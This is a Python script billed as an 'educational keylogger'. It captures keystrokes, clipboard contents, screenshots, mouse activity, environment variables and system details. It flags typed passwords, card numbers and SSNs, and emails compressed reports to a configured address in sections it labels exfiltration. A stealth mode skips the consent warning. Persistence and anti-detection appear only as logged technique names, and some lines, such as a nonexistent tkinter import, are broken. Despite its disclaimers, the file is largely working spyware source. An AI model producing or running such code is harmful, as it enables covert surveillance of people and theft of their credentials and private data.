#!/usr/bin/env python3

import os
import sys
import time
import json
import threading
import hashlib
import base64
import smtplib
import socket
import psutil
import logging
from datetime import datetime, timedelta
from pathlib import Path
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from email.mime.base import MIMEBase
from email import encoders

try:
    from pynput import keyboard, mouse
    from pynput.keyboard import Key, Listener as KeyboardListener
    from pynput.mouse import Listener as MouseListener
    from PIL import ImageGrab
    import tkinter as tk
    from tkinter import clipboard
except ImportError as e:
    print(f"Missing dependencies: {e}")
    print("Install with: pip install pynput pillow")
    sys.exit(1)

class CyberMonitor:
    
    def __init__(self, config_file="monitor_config.json"):
        self.config = self.load_config(config_file)
        self.setup_logging()
        self.setup_directories()

        self.keystroke_buffer = []
        self.mouse_events = []
        self.clipboard_history = []
        self.screenshots = []
        self.system_info = {}

        self.running = False
        self.stealth_mode = self.config.get('stealth_mode', False)

        self.last_keystroke_time = None
        self.typing_patterns = []

        print("🔍 CyberMonitor Educational Keylogger Initialized")
        if not self.stealth_mode:
            self.show_ethical_warning()

    def load_config(self, config_file):
        default_config = {
            "log_directory": "cyber_logs",
            "screenshot_interval": 300,  
            "email_interval": 3600,     
            "max_log_size": 10485760,   
            "stealth_mode": False,
            "capture_screenshots": True,
            "monitor_clipboard": True,
            "monitor_processes": True,
            "email_reports": False,
            "smtp_server": "",
            "email_user": "",
            "email_password": "",
            "target_email": ""
        }

        try:
            with open(config_file, 'r') as f:
                user_config = json.load(f)
                default_config.update(user_config)
        except FileNotFoundError:
            with open(config_file, 'w') as f:
                json.dump(default_config, f, indent=4)
            print(f"📝 Created default config file: {config_file}")

        return default_config

    def setup_logging(self):
        log_dir = Path(self.config['log_directory'])
        log_dir.mkdir(exist_ok=True)

        log_file = log_dir / f"activity_{datetime.now().strftime('%Y%m%d')}.log"
        logging.basicConfig(
            filename=str(log_file),
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            datefmt='%Y-%m-%d %H:%M:%S'
        )

        self.logger = logging.getLogger(__name__)
        self.logger.info("CyberMonitor session started")

        self.keystroke_file = log_dir / f"keystrokes_{datetime.now().strftime('%Y%m%d')}.txt"
        self.mouse_file = log_dir / f"mouse_{datetime.now().strftime('%Y%m%d')}.log"
        self.clipboard_file = log_dir / f"clipboard_{datetime.now().strftime('%Y%m%d')}.log"
        self.system_file = log_dir / f"system_{datetime.now().strftime('%Y%m%d')}.json"
        self.screenshot_dir = log_dir / "screenshots"
        self.screenshot_dir.mkdir(exist_ok=True)

    def setup_directories(self):
        base_dir = Path(self.config['log_directory'])
        dirs = ['screenshots', 'reports', 'encrypted_data']

        for directory in dirs:
            (base_dir / directory).mkdir(parents=True, exist_ok=True)

    def show_ethical_warning(self):
        warning = """
        ⚠️  ETHICAL WARNING ⚠️

        This is an EDUCATIONAL cybersecurity tool!

        LEGAL USE ONLY:
        • Use only on systems you own
        • Never use without explicit permission
        • Intended for cybersecurity education
        • Understand defensive implications

        ILLEGAL USES:
        • Unauthorized system monitoring
        • Stealing credentials or personal data
        • Corporate espionage
        • Identity theft

        By using this tool, you acknowledge that you will
        use it responsibly and legally.

        Continue? (y/N):
        """

        response = input(warning).lower()
        if response != 'y':
            print("Exiting for ethical reasons. Good choice!")
            sys.exit(0)

    # === KEYSTROKE MONITORING ===

    def on_key_press(self, key):
        try:
            current_time = time.time()

            if self.last_keystroke_time:
                interval = current_time - self.last_keystroke_time
                self.typing_patterns.append(interval)
            self.last_keystroke_time = current_time

            if hasattr(key, 'char') and key.char is not None:
                key_data = key.char
            else:
                key_data = f"[{key}]"

            keystroke_entry = {
                'timestamp': datetime.fromtimestamp(current_time).isoformat(),
                'key': key_data,
                'process': self.get_active_window(),
                'timing_interval': interval if self.last_keystroke_time else 0
            }

            self.keystroke_buffer.append(keystroke_entry)

            with open(self.keystroke_file, 'a', encoding='utf-8') as f:
                f.write(f"[{keystroke_entry['timestamp']}] {keystroke_entry['process']}: {key_data}\n")
 
            self.analyze_keystroke_patterns(key_data)

        except Exception as e:
            self.logger.error(f"Error in key press handler: {e}")

    def analyze_keystroke_patterns(self, key_data):
        recent_keys = ''.join([k.get('key', '') for k in self.keystroke_buffer[-50:]])

        patterns = {
            'email': r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b',
            'credit_card': r'\b(?:\d{4}[\s-]?){3}\d{4}\b',
            'ssn': r'\b\d{3}-?\d{2}-?\d{4}\b',
            'password_field': r'password|pwd|pass',
            'login_field': r'username|login|user'
        }

        import re
        for pattern_name, pattern in patterns.items():
            if re.search(pattern, recent_keys, re.IGNORECASE):
                self.logger.warning(f"Potentially sensitive data detected: {pattern_name}")

    # === MOUSE MONITORING ===

    def on_mouse_click(self, x, y, button, pressed):
        if pressed:
            click_data = {
                'timestamp': datetime.now().isoformat(),
                'x': x,
                'y': y,
                'button': str(button),
                'action': 'click',
                'process': self.get_active_window()
            }

            self.mouse_events.append(click_data)

            with open(self.mouse_file, 'a') as f:
                f.write(f"[{click_data['timestamp']}] CLICK: ({x}, {y}) {button} in {click_data['process']}\n")

    def on_mouse_scroll(self, x, y, dx, dy):
        scroll_data = {
            'timestamp': datetime.now().isoformat(),
            'x': x,
            'y': y,
            'dx': dx,
            'dy': dy,
            'action': 'scroll',
            'process': self.get_active_window()
        }

        self.mouse_events.append(scroll_data)

    # === CLIPBOARD MONITORING ===

    def monitor_clipboard(self):
        previous_clipboard = ""

        while self.running:
            try:
                root = tk.Tk()
                root.withdraw()  

                try:
                    current_clipboard = root.clipboard_get()
                except tk.TclError:
                    current_clipboard = ""

                root.destroy()

                if current_clipboard != previous_clipboard and current_clipboard.strip():
                    clipboard_entry = {
                        'timestamp': datetime.now().isoformat(),
                        'content': current_clipboard[:1000],  
                        'length': len(current_clipboard),
                        'hash': hashlib.md5(current_clipboard.encode()).hexdigest()
                    }

                    self.clipboard_history.append(clipboard_entry)

                    with open(self.clipboard_file, 'a', encoding='utf-8') as f:
                        f.write(f"[{clipboard_entry['timestamp']}] CLIPBOARD ({clipboard_entry['length']} chars): {clipboard_entry['content'][:100]}...\n")

                    self.logger.info(f"Clipboard captured: {len(current_clipboard)} characters")
                    previous_clipboard = current_clipboard

                time.sleep(2)  

            except Exception as e:
                self.logger.error(f"Clipboard monitoring error: {e}")
                time.sleep(5)

    # === SCREENSHOT CAPTURE ===

    def capture_screenshots(self):
        screenshot_count = 0

        while self.running:
            try:
                screenshot = ImageGrab.grab()
                timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
                filename = self.screenshot_dir / f"screen_{timestamp}_{screenshot_count:04d}.png"

                screenshot.save(filename)

                screenshot_data = {
                    'timestamp': datetime.now().isoformat(),
                    'filename': str(filename),
                    'size': os.path.getsize(filename),
                    'active_window': self.get_active_window()
                }

                self.screenshots.append(screenshot_data)
                self.logger.info(f"Screenshot captured: {filename}")

                screenshot_count += 1
                time.sleep(self.config['screenshot_interval'])

            except Exception as e:
                self.logger.error(f"Screenshot capture error: {e}")
                time.sleep(60)

    # === SYSTEM RECONNAISSANCE ===

    def gather_system_info(self):
        try:
            info = {
                'timestamp': datetime.now().isoformat(),
                'hostname': socket.gethostname(),
                'platform': sys.platform,
                'architecture': os.uname() if hasattr(os, 'uname') else 'Windows',
                'user': os.getenv('USER') or os.getenv('USERNAME'),
                'python_version': sys.version,
                'working_directory': os.getcwd(),
                'environment_variables': dict(os.environ),
                'cpu_info': {
                    'count': psutil.cpu_count(),
                    'usage': psutil.cpu_percent(interval=1)
                },
                'memory_info': {
                    'total': psutil.virtual_memory().total,
                    'available': psutil.virtual_memory().available,
                    'percent': psutil.virtual_memory().percent
                },
                'disk_usage': {
                    'total': psutil.disk_usage('/').total,
                    'used': psutil.disk_usage('/').used,
                    'free': psutil.disk_usage('/').free
                },
                'network_interfaces': [],
                'running_processes': []
            }

            for interface, addrs in psutil.net_if_addrs().items():
                interface_info = {'name': interface, 'addresses': []}
                for addr in addrs:
                    interface_info['addresses'].append({
                        'family': str(addr.family),
                        'address': addr.address,
                        'netmask': addr.netmask,
                        'broadcast': addr.broadcast
                    })
                info['network_interfaces'].append(interface_info)

            processes = []
            for proc in psutil.process_iter(['pid', 'name', 'memory_percent']):
                try:
                    processes.append(proc.info)
                except (psutil.NoSuchProcess, psutil.AccessDenied):
                    pass

            processes.sort(key=lambda x: x['memory_percent'] or 0, reverse=True)
            info['running_processes'] = processes[:20]

            self.system_info = info

            with open(self.system_file, 'w') as f:
                json.dump(info, f, indent=2, default=str)

            self.logger.info("System information gathered")
            return info

        except Exception as e:
            self.logger.error(f"Error gathering system info: {e}")
            return {}

    def monitor_processes(self):
        known_processes = set()

        while self.running:
            try:
                current_processes = set()
                for proc in psutil.process_iter(['pid', 'name']):
                    try:
                        current_processes.add((proc.info['pid'], proc.info['name']))
                    except (psutil.NoSuchProcess, psutil.AccessDenied):
                        pass

                new_processes = current_processes - known_processes
                for pid, name in new_processes:
                    self.logger.info(f"New process started: {name} (PID: {pid})")

                terminated_processes = known_processes - current_processes
                for pid, name in terminated_processes:
                    self.logger.info(f"Process terminated: {name} (PID: {pid})")

                known_processes = current_processes
                time.sleep(10)

            except Exception as e:
                self.logger.error(f"Process monitoring error: {e}")
                time.sleep(30)

    def get_active_window(self):
        try:
            if sys.platform == "win32":
                import win32gui
                return win32gui.GetWindowText(win32gui.GetForegroundWindow())
            elif sys.platform == "darwin": 
                from AppKit import NSWorkspace
                return NSWorkspace.sharedWorkspace().activeApplication()['NSApplicationName']
            else: 
                try:
                    import subprocess
                    result = subprocess.run(['xdotool', 'getwindowfocus', 'getwindowname'], 
                                          capture_output=True, text=True)
                    return result.stdout.strip()
                except:
                    return "Unknown"
        except:
            return "Unknown"

    # === DATA EXFILTRATION  ===

    def encrypt_data(self, data, key=None):
        if key is None:
            key = hashlib.sha256(b"educational_key").digest()

        encrypted = bytearray()
        for i, byte in enumerate(data.encode()):
            encrypted.append(byte ^ key[i % len(key)])

        return base64.b64encode(encrypted).decode()

    def generate_report(self):
        report = {
            'report_timestamp': datetime.now().isoformat(),
            'session_duration': time.time() - self.start_time,
            'statistics': {
                'total_keystrokes': len(self.keystroke_buffer),
                'total_mouse_events': len(self.mouse_events),
                'clipboard_captures': len(self.clipboard_history),
                'screenshots_taken': len(self.screenshots),
                'average_typing_speed': self.calculate_typing_speed(),
                'most_active_applications': self.get_most_active_apps()
            },
            'system_info': self.system_info,
            'security_observations': self.analyze_security_patterns()
        }

        report_file = Path(self.config['log_directory']) / 'reports' / f"report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(report_file, 'w') as f:
            json.dump(report, f, indent=2, default=str)

        self.logger.info(f"Report generated: {report_file}")
        return report

    def calculate_typing_speed(self):
        if len(self.typing_patterns) < 2:
            return 0

        avg_interval = sum(self.typing_patterns) / len(self.typing_patterns)

        if avg_interval > 0:
            chars_per_second = 1 / avg_interval
            wpm = (chars_per_second * 60) / 5
            return round(wpm, 2)

        return 0

    def get_most_active_apps(self):
        app_counts = {}
        for keystroke in self.keystroke_buffer:
            app = keystroke.get('process', 'Unknown')
            app_counts[app] = app_counts.get(app, 0) + 1

        return sorted(app_counts.items(), key=lambda x: x[1], reverse=True)[:10]

    def analyze_security_patterns(self):
        observations = []

        password_indicators = 0
        for keystroke in self.keystroke_buffer:
            if any(term in keystroke.get('process', '').lower() 
                   for term in ['password', 'login', 'signin', 'auth']):
                password_indicators += 1

        if password_indicators > 10:
            observations.append("High frequency of password-related activity detected")

        sensitive_clipboard = 0
        for clip in self.clipboard_history:
            content = clip['content'].lower()
            if any(term in content for term in ['password', 'ssn', 'credit', 'bank']):
                sensitive_clipboard += 1

        if sensitive_clipboard > 0:
            observations.append(f"Potentially sensitive data in clipboard: {sensitive_clipboard} instances")

        if self.calculate_typing_speed() < 20:
            observations.append("Slow typing speed detected - may indicate careful data entry")

        return observations

    # === EMAIL EXFILTRATION  ===

    def send_report_email(self, report):
        if not self.config.get('email_reports'):
            return

        try:
            msg = MIMEMultipart()
            msg['From'] = self.config['email_user']
            msg['To'] = self.config['target_email']
            msg['Subject'] = f"CyberMonitor Report - {datetime.now().strftime('%Y-%m-%d %H:%M')}"

            body = f"""
            CyberMonitor Educational Report
            ===============================

            Session Duration: {report['session_duration']:.2f} seconds
            Total Keystrokes: {report['statistics']['total_keystrokes']}
            Screenshots: {report['statistics']['screenshots_taken']}

            This is an educational demonstration of data exfiltration techniques.
            """

            msg.attach(MIMEText(body, 'plain'))

            import gzip
            import json
            compressed_report = gzip.compress(json.dumps(report).encode())

            attachment = MIMEBase('application', 'octet-stream')
            attachment.set_payload(compressed_report)
            encoders.encode_base64(attachment)
            attachment.add_header(
                'Content-Disposition',
                f'attachment; filename="report_{datetime.now().strftime("%Y%m%d_%H%M%S")}.gz"'
            )
            msg.attach(attachment)

            server = smtplib.SMTP(self.config['smtp_server'], 587)
            server.starttls()
            server.login(self.config['email_user'], self.config['email_password'])
            server.send_message(msg)
            server.quit()

            self.logger.info("Report email sent successfully")

        except Exception as e:
            self.logger.error(f"Email sending failed: {e}")

    # === STEALTH AND PERSISTENCE ===

    def install_persistence(self):
        # NOTE: This is for educational understanding only!
        # Real malware uses these techniques

        persistence_methods = {
            'registry_autorun': 'HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run',
            'startup_folder': os.path.expanduser('~/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup'),
            'scheduled_task': 'Task Scheduler integration',
            'service_installation': 'Windows Service registration',
            'cron_job': '/etc/crontab entry (Linux)',
            'login_items': 'macOS Login Items'
        }

        self.logger.info("Educational note: Persistence techniques demonstration")
        for method, description in persistence_methods.items():
            self.logger.info(f"Persistence method: {method} - {description}")

    def anti_detection_techniques(self):
        techniques = [
            "Process name spoofing",
            "Rootkit-style hiding",
            "Virtual machine detection",
            "Sandbox evasion",
            "Network traffic obfuscation",
            "Code obfuscation and packing",
            "Anti-debugging techniques"
        ]

        self.logger.info("Educational note: Anti-detection techniques")
        for technique in techniques:
            self.logger.info(f"Anti-detection: {technique}")

    # === MAIN CONTROL METHODS ===

    def start_monitoring(self):
        print("🚀 Starting CyberMonitor...")
        print("⚠️  Remember: Educational use only!")

        self.running = True
        self.start_time = time.time()

        self.gather_system_info()

        threads = []

        keyboard_thread = threading.Thread(target=self.start_keyboard_listener, daemon=True)
        threads.append(keyboard_thread)

        mouse_thread = threading.Thread(target=self.start_mouse_listener, daemon=True)
        threads.append(mouse_thread)

        if self.config.get('monitor_clipboard'):
            clipboard_thread = threading.Thread(target=self.monitor_clipboard, daemon=True)
            threads.append(clipboard_thread)

        if self.config.get('capture_screenshots'):
            screenshot_thread = threading.Thread(target=self.capture_screenshots, daemon=True)
            threads.append(screenshot_thread)

        if self.config.get('monitor_processes'):
            process_thread = threading.Thread(target=self.monitor_processes, daemon=True)
            threads.append(process_thread)

        for thread in threads:
            thread.start()

        report_thread = threading.Thread(target=self.periodic_reporting, daemon=True)
        threads.append(report_thread)
        report_thread.start()

        self.install_persistence()
        self.anti_detection_techniques()

        print("✅ All monitoring systems active")
        print("📊 Logs being written to:", self.config['log_directory'])
        print("🛑 Press Ctrl+C to stop monitoring")

        try:
            while self.running:
                time.sleep(1)
        except KeyboardInterrupt:
            self.stop_monitoring()

    def start_keyboard_listener(self):
        with KeyboardListener(on_press=self.on_key_press) as listener:
            while self.running:
                time.sleep(0.1)
            listener.stop()

    def start_mouse_listener(self):
        with MouseListener(on_click=self.on_mouse_click, on_scroll=self.on_mouse_scroll) as listener:
            while self.running:
                time.sleep(0.1)
            listener.stop()

    def periodic_reporting(self):
        while self.running:
            time.sleep(self.config.get('email_interval', 3600))
            if self.running:
                report = self.generate_report()
                if self.config.get('email_reports'):
                    self.send_report_email(report)

    def stop_monitoring(self):
        print("\n🛑 Stopping CyberMonitor...")
        self.running = False

        final_report = self.generate_report()

        self.logger.info("CyberMonitor session ended")
        self.logger.info(f"Total keystrokes captured: {len(self.keystroke_buffer)}")
        self.logger.info(f"Total mouse events: {len(self.mouse_events)}")
        self.logger.info(f"Screenshots taken: {len(self.screenshots)}")
        self.logger.info(f"Clipboard captures: {len(self.clipboard_history)}")

        print("📊 Final Report Generated")
        print("🔍 Session Summary:")
        print(f"   • Keystrokes: {len(self.keystroke_buffer)}")
        print(f"   • Mouse Events: {len(self.mouse_events)}")
        print(f"   • Screenshots: {len(self.screenshots)}")
        print(f"   • Clipboard: {len(self.clipboard_history)}")
        print(f"   • Session Duration: {time.time() - self.start_time:.2f} seconds")
        print(f"📁 All data saved to: {self.config['log_directory']}")

        print("\n✅ CyberMonitor stopped safely")
        print("📚 Remember: Use this knowledge for defensive cybersecurity!")

def main():
    print("🎓 CyberMonitor v2.0 - Educational Keylogger")
    print("=" * 50)

    try:
        monitor = CyberMonitor()
        monitor.start_monitoring()
    except Exception as e:
        print(f"❌ Error: {e}")
        logging.error(f"Fatal error: {e}")

if __name__ == "__main__":
    main()
